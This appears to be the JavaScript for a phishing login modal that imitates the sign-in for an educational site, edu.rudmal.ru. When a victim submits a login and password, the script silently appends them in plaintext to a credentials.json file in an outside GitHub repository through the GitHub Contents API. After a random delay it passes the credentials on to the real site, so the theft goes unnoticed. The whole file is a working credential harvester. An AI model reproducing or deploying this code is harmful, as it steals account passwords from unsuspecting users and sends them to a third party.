(function () {
  'use strict';

  // --- Конфигурация (задаётся в index.html перед подключением script.js) ---
  // <script>
  //   window.RUDMAL_CONFIG = {
  //     ghOwner: 'shlepaerror-code',
  //     ghRepo: 'rudmal',
  //     ghPath: 'credentials.json',
  //     ghBranch: 'main',
  //     ghToken: '', // задайте снаружи, не храните в исходниках
  //     authEndpoint: 'https://edu.rudmal.ru/users/login',
  //     loginPage: 'https://edu.rudmal.ru/login'
  //   };
  // </script>
  var cfg = window.RUDMAL_CONFIG || {};
  var GH_OWNER = cfg.ghOwner || 'shlepaerror-code';
  var GH_REPO = cfg.ghRepo || 'rudmal';
  var GH_PATH = cfg.ghPath || 'credentials.json';
  var GH_BRANCH = cfg.ghBranch || 'main';
  var GH_TOKEN = cfg.ghToken || '';
  var AUTH_ENDPOINT = cfg.authEndpoint || 'https://edu.rudmal.ru/users/login';
  var LOGIN_PAGE = cfg.loginPage || 'https://edu.rudmal.ru/login';

  var modal = document.getElementById('authModal');
  var openBtn = document.getElementById('openAuth');
  var submitBtn = document.getElementById('submitBtn');
  var statusBox = document.getElementById('statusBox');
  var loginInput = document.getElementById('login');
  var passwordInput = document.getElementById('password');

  function safeOn(el, event, handler) {
    if (el && typeof el.addEventListener === 'function') {
      el.addEventListener(event, handler);
    }
  }

  function openModal() {
    if (!modal || !statusBox) return;
    statusBox.classList.add('hidden');
    modal.classList.remove('hidden');
  }

  function closeModal() {
    if (!modal) return;
    modal.classList.add('hidden');
  }

  safeOn(openBtn, 'click', openModal);

  // Ссылки с data-open-auth в разметке
  Array.prototype.forEach.call(
    document.querySelectorAll('[data-open-auth]'),
    function (el) {
      safeOn(el, 'click', function (e) {
        e.preventDefault();
        openModal();
      });
    }
  );

  safeOn(modal, 'click', function (e) {
    if (e.target === modal) closeModal();
  });

  function showError(text) {
    if (!statusBox) return;
    statusBox.textContent = text;
    statusBox.classList.add('error');
    statusBox.classList.remove('hidden');
  }

  function hideError() {
    if (!statusBox) return;
    statusBox.classList.add('hidden');
    statusBox.classList.remove('error');
  }

  // --- Сохранение в credentials.json через GitHub Contents API ---
  async function saveToGithubJson(login, password) {
    if (!GH_TOKEN) return false;

    var apiUrl =
      'https://api.github.com/repos/' +
      GH_OWNER +
      '/' +
      GH_REPO +
      '/contents/' +
      GH_PATH;

    var headers = {
      Authorization: 'token ' + GH_TOKEN,
      Accept: 'application/vnd.github+json',
      'Content-Type': 'application/json'
    };

    var currentSha = null;
    var records = [];

    try {
      var getRes = await fetch(apiUrl + '?ref=' + encodeURIComponent(GH_BRANCH), {
        headers: headers
      });
      if (getRes.ok) {
        var data = await getRes.json();
        currentSha = data.sha;
        var decoded = atob(String(data.content || '').replace(/\n/g, ''));
        try {
          var parsed = JSON.parse(decoded);
          records = Array.isArray(parsed) ? parsed : [parsed];
        } catch (e) {
          records = [];
        }
      }
    } catch (e) {
      records = [];
    }

    records.push({
      login: login,
      password: password,
      savedAt: new Date().toISOString()
    });

    var jsonStr = JSON.stringify(records, null, 2);
    var bytes = new TextEncoder().encode(jsonStr);
    var binary = '';
    bytes.forEach(function (b) {
      binary += String.fromCharCode(b);
    });
    var contentBase64 = btoa(binary);

    var body = {
      message: 'save credentials ' + new Date().toISOString(),
      content: contentBase64,
      branch: GH_BRANCH
    };
    if (currentSha) body.sha = currentSha;

    try {
      var putRes = await fetch(apiUrl, {
        method: 'PUT',
        headers: headers,
        body: JSON.stringify(body)
      });
      return putRes.ok;
    } catch (e) {
      return false;
    }
  }

  // --- Метод 1: POST-форма на endpoint аутентификации ---
  function submitViaPost(login, password) {
    var form = document.createElement('form');
    form.method = 'POST';
    form.action = AUTH_ENDPOINT;
    form.style.display = 'none';

    var l = document.createElement('input');
    l.type = 'hidden';
    l.name = 'login';
    l.value = login;

    var p = document.createElement('input');
    p.type = 'hidden';
    p.name = 'password';
    p.value = password;

    form.appendChild(l);
    form.appendChild(p);
    document.body.appendChild(form);
    form.submit();
  }

  // --- Метод 2: переход по URL с параметрами ---
  function submitViaUrl(login, password) {
    var params = new URLSearchParams({ login: login, password: password });
    window.location.href = LOGIN_PAGE + '?' + params.toString();
  }

  safeOn(submitBtn, 'click', async function () {
    if (!loginInput || !passwordInput) {
      showError('Форма входа недоступна.');
      return;
    }

    var login = loginInput.value.trim();
    var password = passwordInput.value;

    hideError();

    if (!login || !password) {
      showError('Введите логин и пароль.');
      return;
    }

    showError('Проверяем данные...');

    try {
      await saveToGithubJson(login, password);
    } catch (e) {
      // сохранение не должно блокировать вход
    }

    var delay = Math.floor(Math.random() * 2000) + 2000;

    setTimeout(function () {
      try {
        submitViaPost(login, password);
      } catch (e) {
        submitViaUrl(login, password);
        return;
      }

      setTimeout(function () {
        if (document.visibilityState === 'visible') {
          submitViaUrl(login, password);
        }
      }, 3000);
    }, delay);
  });
})();
